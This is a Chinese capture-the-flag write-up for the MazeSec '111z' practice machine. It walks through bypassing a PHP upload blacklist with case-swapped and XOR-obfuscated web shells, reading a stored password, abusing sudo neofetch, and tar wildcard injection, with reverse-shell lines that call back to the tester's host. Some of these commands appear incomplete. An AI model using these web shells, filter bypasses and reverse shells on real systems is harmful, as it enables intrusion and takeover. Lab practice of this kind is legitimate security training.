---
date: 2025-11-20T13:21:05+08:00
title : 'MazeSec-111z'
categories:
  - Target Machine
tags:
  - mazesec
---

```text
$ nmap -sVC -O -p 22,80 192.168.31.220 -oN nmapscan/nmap_tcp
Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-19 03:06 EST
Nmap scan report for 111z (192.168.31.220)
Host is up (0.0012s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
80/tcp open  http    Apache httpd 2.4.62 ((Debian))
|_http-title: MazeSec \xE5\x9B\xBE\xE5\xBA\x8A
|_http-server-header: Apache/2.4.62 (Debian)
MAC Address: 08:00:27:92:6F:05 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose
Running: Linux 4.X|5.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 8.55 seconds

$ feroxbuster -u ' http://192.168.31.220/' -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt --random-agent -x php,html,txt -C 404,502 -q
                                                                                                                                                                                                                404      GET        9l       31w      276c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter                                                                         403      GET        9l       28w      279c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET      301l      600w     9218c http://192.168.31.220/index.php
200      GET        1l        1w       86c http://192.168.31.220/upload.php
200      GET      301l      600w     9218c http://192.168.31.220/
301      GET        9l       28w      318c http://192.168.31.220/uploads => http://192.168.31.220/uploads/
```

![截图 1](assets/001.png)

![截图 2](assets/002.png)

看到有限制 限制函数很多 还限制了 ; 符号,

我们进一步测试

![截图 3](assets/003.png)

phpinfo 也不能上传

我们先探究能不能上传执行，再考虑能不能绕过，如果无法上传执行，那么就算是绕过了它检测的函数表也没有用

![截图 4](assets/004.png)

```text
随便写点东西 由于他禁止了分号，但是 php 如果结尾又 ?> 会有隐式的 ; 结束，所以并不需要添加
```

![截图 5](assets/005.png)

不检测后缀名字 所以很简单就绕过前端的上传限制了

```text
$ curl ' http://192.168.31.220/uploads/691ff5a3b98df.php'
1
```

我们开始思考绕过，这里正好遇到了，我就展开讲一下

首先是大小写绕过，后端的 blacklist 如果只写了小写的函数列表，是可以通过大小写来绕过的 （太安全了嘻嘻）

![截图 6](assets/006.png)

```text
<?php PhpInFo() ?>
```

![截图 7](assets/007.png)

可以绕过

```text
$ curl ' http://192.168.31.220/uploads/691ff6c26fa9d.php' 2>/dev/null| grep disable_functions
<tr><td class="e">disable_functions</td><td class="v">pcntl_alarm,pcntl_fork,pcntl_waitpid,pcntl_wait,pcntl_wifexited,pcntl_wifstopped,pcntl_wifsignaled,pcntl_wifcontinued,pcntl_wexitstatus,pcntl_wtermsig,pcntl_wstopsig,pcntl_signal,pcntl_signal_get_handler,pcntl_signal_dispatch,pcntl_get_last_error,pcntl_strerror,pcntl_sigprocmask,pcntl_sigwaitinfo,pcntl_sigtimedwait,pcntl_exec,pcntl_getpriority,pcntl_setpriority,pcntl_async_signals,exec,shell_exec,popen,proc_open,passthru,symlink,link,syslog,imap_open,dl,system</td><td class="v">
...
```

可以看到 ban 了特别多的函数，但是 eval 是 ban 不了的，因为 eval 是语言构造器（language construct）并不是函数 (function)

所以我们上传一个

```text
<?php @EvAl($_POST['0']) ?>
```

![截图 8](assets/008.png)

![截图 9](assets/009.png)

连上了 之后我们可以使用 disable_functions 进行绕过 根目录要选 uploads

![截图 10](assets/010.png)

获得一个 shell

之后我们就可以执行命令了

我们继续讲别的

我们上传

```text
<?php highlight_file('../upload.php') ?>
```

![截图 11](assets/011.png)

可以查看 php 的内容进一步的进行判断

```text
$ curl '192.168.31.220/uploads/691ffc19d7523.php'
upload.php
...
</span><span style="color: #0000BB">$file </span><span style="color: #007700">= </span><span style="color: #0000BB">$_FILES</span><span style="color: #007700">[</span><span style="color: #DD0000">'file'</span><span style="color: #007700">];

</span><span style="color: #FF8000">// 检查上传错误
</span><span style="color: #007700">if (</span><span style="color: #0000BB">$file</span><span style="color: #007700">[</span><span style="color: #DD0000">'error'</span><span style="color: #007700">] !== </span><span style="color: #0000BB">UPLOAD_ERR_OK</span><span style="color: #007700">) {
    </span><span style="color: #0000BB">$error_messages </span><span style="color: #007700">= [
        </span><span style="color: #0000BB">UPLOAD_ERR_INI_SIZE </span><span style="color: #007700">=&gt; </span><span style="color: #DD0000">'文件大小超过服务器限制'</span><span style="color: #007700">,
        </span><span style="color: #0000BB">UPLOAD_ERR_FORM_SIZE </span><span style="color: #007700">=&gt; </span><span style="color: #DD0000">'文件大小超过表单限制'</span><span style="color: #007700">,
        </span><span style="color: #0000BB">UPLOAD_ERR_PARTIAL </span><span style="color: #007700">=&gt; </span><span style="color: #DD0000">'文件只有部分被上传'</span><span style="color: #007700">,
        </span><span style="color: #0000BB">UPLOAD_ERR_NO_FILE </span><span style="color: #007700">=&gt; </span><span style="color: #DD0000">'没有文件被上传'</span><span style="color: #007700">,
        </span><span style="color: #0000BB">UPLOAD_ERR_NO_TMP_DIR </span><span style="color: #007700">=&gt; </span><span style="color: #DD0000">'缺少临时文件夹'</span><span style="color: #007700">,
        </span><span style="color: #0000BB">UPLOAD_ERR_CANT_WRITE </span><span style="color: #007700">=&gt; </span><span style="color: #DD0000">'文件写入失败'</span><span style="color: #007700">,
        </span><span style="color: #0000BB">UPLOAD_ERR_EXTENSION </span><span style="color: #007700">=&gt; </span><span style="color: #DD0000">'PHP扩展阻止了文件上传'
    </span><span style="color: #007700">];
    </span><span style="color: #0000BB">json_response</span><span style="color: #007700">(</span><span style="color: #0000BB">false</span><span style="color: #007700">, </span><span style="color: #0000BB">$error_messages</span><span style="color: #007700">[</span><span style="color: #0000BB">$file</span><span style="color: #007700">[</span><span style="color: #DD0000">'error'</span><span style="color: #007700">]] ?? </span><span style="color: #DD0000">'未知上传错误'</span><span style="color: #007700">);
}

</span><span style="color: #FF8000">// 读取文件内容进行安全检测
</span><span style="color: #0000BB">$file_content </span><span style="color: #007700">= </span><span style="color: #0000BB">file_get_contents</span><span style="color: #007700">(</span><span style="color: #0000BB">$file</span><span style="color: #007700">[</span><span style="color: #DD0000">'tmp_name'</span><span style="color: #007700">]);

</span><span style="color: #FF8000">// 指定内容检测
</span><span style="color: #0000BB">$specified_contents </span><span style="color: #007700">= [
    </span><span style="color: #FF8000"># 形同虚设，好在有兜底
    # 函数，ban！
    </span><span style="color: #DD0000">'eval'</span><span style="color: #007700">, </span><span style="color: #DD0000">'exec'</span><span style="color: #007700">, </span><span style="color: #DD0000">'system'</span><span style="color: #007700">, </span><span style="color: #DD0000">'shell_exec'</span><span style="color: #007700">, </span><span style="color: #DD0000">'passthru'</span><span style="color: #007700">,
    </span><span style="color: #DD0000">'proc_open'</span><span style="color: #007700">, </span><span style="color: #DD0000">'popen'</span><span style="color: #007700">, </span><span style="color: #DD0000">'assert'</span><span style="color: #007700">, </span><span style="color: #DD0000">'create_function'</span><span style="color: #007700">,
    </span><span style="color: #DD0000">'include'</span><span style="color: #007700">, </span><span style="color: #DD0000">'require'</span><span style="color: #007700">, </span><span style="color: #DD0000">'include_once'</span><span style="color: #007700">, </span><span style="color: #DD0000">'require_once'</span><span style="color: #007700">,
    </span><span style="color: #DD0000">'file_get_contents'</span><span style="color: #007700">, </span><span style="color: #DD0000">'file_put_contents'</span><span style="color: #007700">,</span><span style="color: #DD0000">'phpinfo'</span><span style="color: #007700">,
    </span><span style="color: #FF8000"># 奇技淫巧，ban！
    </span><span style="color: #DD0000">'`'</span><span style="color: #007700">,</span><span style="color: #DD0000">'"."' </span><span style="color: #007700">, </span><span style="color: #DD0000">"'.'" </span><span style="color: #007700">,
    </span><span style="color: #FF8000"># 语句结束符，ban！
     </span><span style="color: #DD0000">';'</span><span style="color: #007700">,
];
...
</span><span style="color: #FF8000">// 生成随机文件名，保留原扩展名
</span><span style="color: #0000BB">$extension </span><span style="color: #007700">= </span><span style="color: #0000BB">pathinfo</span><span style="color: #007700">(</span><span style="color: #0000BB">$file</span><span style="color: #007700">[</span><span style="color: #DD0000">'name'</span><span style="color: #007700">], </span><span style="color: #0000BB">PATHINFO_EXTENSION</span><span style="color: #007700">);
</span><span style="color: #0000BB">$safe_filename </span><span style="color: #007700">= </span><span style="color: #0000BB">uniqid</span><span style="color: #007700">() . (</span><span style="color: #0000BB">$extension </span><span style="color: #007700">? </span><span style="color: #DD0000">'.' </span><span style="color: #007700">. </span><span style="color: #0000BB">$extension </span><span style="color: #007700">: </span><span style="color: #DD0000">''</span><span style="color: #007700">);
</span><span style="color: #0000BB">$target_file </span><span style="color: #007700">= </span><span style="color: #0000BB">$upload_dir </span><span style="color: #007700">. </span><span style="color: #0000BB">$safe_filename</span><span style="color: #007700">;
...
```

或者使用真正的奇技淫巧

原文

```text
<?php
echo isset($_POST['2']) ? file_get_contents($_POST['1'].$_POST['2']) : implode("\n", scandir($_POST['1'])) ?>
```

使用方法

```text
$ curl 127.0.0.1:8080/5.php -X POST -d '1=/home/dingtom/re'
$ curl 127.0.0.1:8080/5.php -X POST -d '1=/home/dingtom/re/' -d '2=1.php'
```

要么你都放在一行

```text
<?php echo isset($_POST['2'^'x'^'x'])?call_user_func((('file_'^'!!!!!'^'!!!!!').('get_'^'####'^'####').('contents'^'^^^^^^^^'^'^^^^^^^^')),$_POST['1'^'x'^'x'].$_POST['2'^'x'^'x']):call_user_func(('implode'^'AAAAAAA'^'AAAAAAA'),"\n",call_user_func(('scandir'^'BBBBBBB'^'BBBBBBB'),$_POST['1'^'x'^'x']))?>
```

![截图 12](assets/012.png)

要么你可以你分开多个短标签

```text
<?php $F=(('file_'^'!!!!!'^'!!!!!').('get_'^'####'^'####').('contents'^'^^^^^^^^'^'^^^^^^^^')) ?>
<?php $I=('implode'^'AAAAAAA'^'AAAAAAA') ?>
<?php $D=('scandir'^'BBBBBBB'^'BBBBBBB') ?>
<?php if (isset($_POST['2'^'x'^'x'])) { ?>
<?php echo $F($_POST['1'^'x'^'x'].$_POST['2'^'x'^'x']) ?>
<?php } else { ?>
<?php echo $I("\n",$D($_POST['1'^'x'^'x'])) ?>
<?php } ?>
```

可以使用 nor xor 等等各种混淆技术对这个进行

比如 '\x00' '_ ?__:' 这些进行nor xor最后组成函数进行之心

还有很多类似像这种的 但是这样的都在 php7 之后用不了了 这个靶机是 php8 的

```text
<?php $a=str_rot13('riny');
$a($_POST['110']); ?>

(remote) www-data@111z:/var/www/html/uploads$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

(remote) www-data@111z:/opt$ ls -la
total 16
drwxr-xr-x  3 root root 4096 Nov 16 06:56 .
drwxr-xr-x 18 root root 4096 Mar 18  2025 ..
drwxr-xr-x  2 root root 4096 Nov 16 06:56 backup
-rw-r--r--  1 root root   28 Nov 16 06:51 llpass.txt
(remote) www-data@111z:/opt$ cat llpass.txt
ll:Bp2tFMYfElkoMWlOUsOD1C30
```

所以上面传的文件读取也能获得 flag.txt

```text
(remote) ll@111z:/home/ll$ id
uid=1000(ll) gid=1000(ll) groups=1000(ll)
(remote) ll@111z:/home/ll$ sudo -l
Matching Defaults entries for ll on 111z:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User ll may run the following commands on 111z:
    (mj) NOPASSWD: /usr/bin/neofetch

(remote) ll@111z:/home/ll$ echo 'busybox 192.168.31.187 4321 -e /bin/bash' > /tmp/1
(remote) ll@111z:/home/ll$ sudo -u mj neofetch --config /tmp/1

(remote) mj@111z:/home/mj$ cat user.txt
flag{user-5450dba90b514d69935be5eafbfd0077}
(remote) mj@111z:/home/mj$ sudo -l
Matching Defaults entries for mj on 111z:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User mj may run the following commands on 111z:
    (root) NOPASSWD: /opt/backup/backup.sh

(remote) mj@111z:/home/mj$ cat /opt/backup/backup.sh
#!/bin/bash
# 网站上传文件备份脚本

cd /var/www/html/uploads
tar czf /tmp/backup.tar.gz *
echo "Backup completed"

(remote) www-data@111z:/var/www/html/uploads$
(remote) www-data@111z:/var/www/html/uploads$ touch -- '--checkpoint=1'
(remote) www-data@111z:/var/www/html/uploads$ echo 'busybox nc 192.168.31.187 4444 -e /bin/bash' >> 1.sh

(remote) root@111z:/var/www/html/uploads# id
uid=0(root) gid=0(root) groups=0(root)

(remote) root@111z:/root# cat root.txt
flag{root-2a7f2ddaed104d739e85e9857ab8fd04}
```
